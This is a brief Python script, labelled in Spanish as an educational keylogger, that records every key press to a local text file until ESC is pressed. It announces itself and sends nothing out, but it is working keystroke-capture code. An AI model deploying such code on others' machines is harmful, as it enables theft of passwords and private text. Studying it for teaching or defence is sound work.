import keyboard
from datetime import datetime

print("KEYLOGGER EDUCATIVO")
print("Presiona ESC para detener")
archivo = open("teclas.txt", "a", encoding="utf-8")
archivo.write(f"\n--- Sesión: {datetime.now()} ---\n")

def guardar_tecla(evento):
    if evento.event_type == "down":
        tecla = evento.name
        if tecla == "space":
            tecla = " "
        elif tecla == "enter":
            tecla = "\n"
        elif len(tecla) > 1:
            tecla = f"[{tecla}]"
        archivo.write(tecla)
        archivo.flush()  # Guardar inmediatamente

keyboard.on_press(guardar_tecla)
print("\nRegistrando teclas...\n")
keyboard.wait("esc")
archivo.write(f"\n--- Fin: {datetime.now()} ---\n")
archivo.close()
print("\nKeylogger detenido")
print("Teclas guardadas en: teclas.txt")